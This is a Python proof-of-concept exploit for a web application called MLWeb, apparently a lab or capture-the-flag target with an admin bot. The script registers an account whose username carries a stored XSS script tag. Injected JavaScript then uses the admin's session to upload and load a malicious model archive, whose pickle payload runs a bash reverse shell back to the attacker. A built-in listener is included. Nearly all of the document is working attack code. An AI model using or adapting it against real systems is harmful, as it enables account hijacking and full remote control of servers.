#!/usr/bin/env python3
"""Proof of concept for MLWeb: stored XSS -> admin model load -> pickle RCE."""

import argparse
import http.server
import os
import pickle
import requests
import socket
import threading
import time
import zipfile
from urllib.parse import urljoin


def build_evil_zip(command, out_path):
    work = os.path.dirname(os.path.abspath(out_path)) or "."
    model_type_path = os.path.join(work, "model_type.txt")
    deploy_path = os.path.join(work, "deploy_model.zip")

    with open(model_type_path, "w", encoding="utf-8") as f:
        f.write("torch")

    class RCE:
        def __reduce__(self):
            return (os.system, (command,))

    with open(deploy_path, "wb") as f:
        pickle.dump(RCE(), f)

    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as z:
        z.write(model_type_path, "model_type.txt")
        z.write(deploy_path, "deploy_model.zip")

    return out_path


def make_handler(attacker_origin, evil_zip_path):
    class Handler(http.server.BaseHTTPRequestHandler):
        def _cors(self):
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Access-Control-Allow-Methods", "GET, OPTIONS")
            self.send_header("Access-Control-Allow-Headers", "*")

        def do_OPTIONS(self):
            self.send_response(204)
            self._cors()
            self.end_headers()

        def do_GET(self):
            if self.path == "/x":
                js = f"""
(async () => {{
  try {{
    const r = await fetch({attacker_origin!r} + "/evil.zip");
    const b = await r.blob();
    const f = new File([b], "evil.zip", {{type: "application/zip"}});
    const fd = new FormData();
    fd.append("file", f);
    await fetch("/upload", {{method: "POST", body: fd, credentials: "include"}});
    const html = await (await fetch("/files", {{credentials: "include"}})).text();
    const ids = [...html.matchAll(/\\\\/model\\\\/load\\\\/(\\\\d+)/g)].map(m => Number(m[1]));
    if (!ids.length) throw new Error("uploaded model id not found");
    await fetch("/model/load/" + Math.max(...ids), {{credentials: "include"}});
  }} catch (e) {{
    console.error("MLWeb exploit failed:", e);
  }}
}})();
"""
                data = js.encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/javascript")
                self.send_header("Content-Length", str(len(data)))
                self._cors()
                self.end_headers()
                self.wfile.write(data)
            elif self.path == "/evil.zip":
                with open(evil_zip_path, "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.send_header("Content-Type", "application/zip")
                self.send_header("Content-Length", str(len(data)))
                self._cors()
                self.end_headers()
                self.wfile.write(data)
            else:
                self.send_response(404)
                self.end_headers()

        def log_message(self, *args):
            return

    return Handler


def main():
    parser = argparse.ArgumentParser(description="MLWeb RCE proof of concept")
    parser.add_argument("--target", default="http://127.0.0.1:5000", help="target base URL")
    parser.add_argument("--attacker-host", default="127.1", help="host reachable by the admin bot")
    parser.add_argument("--attacker-port", type=int, default=8080, help="attacker HTTP port")
    parser.add_argument("--lhost", default="127.0.0.1", help="reverse shell connect host")
    parser.add_argument("--lport", type=int, default=4444, help="reverse shell connect port")
    parser.add_argument("--command", help="override command executed by pickle payload")
    parser.add_argument("--username-password", default="poc-password", help="attacker account password")
    parser.add_argument("--no-listen", action="store_true", help="do not start a reverse shell listener")
    args = parser.parse_args()

    target = args.target.rstrip("/")
    attacker_host = args.attacker_host
    attacker_port = args.attacker_port
    attacker_origin = f"http://{attacker_host}:{attacker_port}"

    if args.command:
        command = args.command
    else:
        command = f"bash -c 'bash -i >& /dev/tcp/{args.lhost}/{args.lport} 0>&1'"

    username = f"'>{chr(60)}script src=//{attacker_host}:{attacker_port}/x{chr(62)}"
    if len(username) > 32:
        raise SystemExit(f"generated username is {len(username)} chars; max is 32. Use a shorter attacker host/port.")

    evil_zip_path = os.path.join(os.getcwd(), "evil.zip")
    build_evil_zip(command, evil_zip_path)

    handler = make_handler(attacker_origin, evil_zip_path)
    httpd = http.server.HTTPServer(("0.0.0.0", attacker_port), handler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    time.sleep(0.5)
    print(f"[*] attacker HTTP server listening on 0.0.0.0:{attacker_port}")
    print(f"[*] generated {evil_zip_path}")
    print(f"[*] XSS username: {username}")

    listener_thread = None
    if not args.no_listen:
        def listener():
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind(("0.0.0.0", args.lport))
            sock.listen(1)
            print(f"[*] reverse shell listener on 0.0.0.0:{args.lport}")
            conn, addr = sock.accept()
            print(f"[+] shell connected from {addr[0]}:{addr[1]}")

            def reader():
                while True:
                    try:
                        data = conn.recv(4096)
                    except OSError:
                        break
                    if not data:
                        break
                    try:
                        import sys
                        sys.stdout.buffer.write(data)
                        sys.stdout.buffer.flush()
                    except Exception:
                        break

            threading.Thread(target=reader, daemon=True).start()
            try:
                import sys
                while True:
                    line = sys.stdin.readline()
                    if not line:
                        break
                    conn.sendall(line.encode())
            except KeyboardInterrupt:
                pass
            finally:
                conn.close()
                sock.close()

        listener_thread = threading.Thread(target=listener, daemon=True)
        listener_thread.start()
        time.sleep(0.5)

    session = requests.Session()
    r = session.post(urljoin(target + "/", "register"), data={
        "username": username,
        "password": args.username_password,
    }, allow_redirects=True)
    if "already exists" in r.text:
        r = session.post(urljoin(target + "/", "login"), data={
            "username": username,
            "password": args.username_password,
        }, allow_redirects=True)
    r.raise_for_status()
    print("[*] registered or logged in attacker account")

    print("[*] triggering admin bot visit (this blocks for a few seconds)")
    r = session.get(urljoin(target + "/", "profile/visit"), allow_redirects=True, timeout=30)
    r.raise_for_status()
    print("[*] bot visit finished; payload should have executed")

    if listener_thread is not None:
        print("[*] waiting for reverse shell; press Ctrl+C to exit")
        try:
            listener_thread.join()
        except KeyboardInterrupt:
            pass
    else:
        print("[*] no listener started; verify command execution on target")


if __name__ == "__main__":
    main()
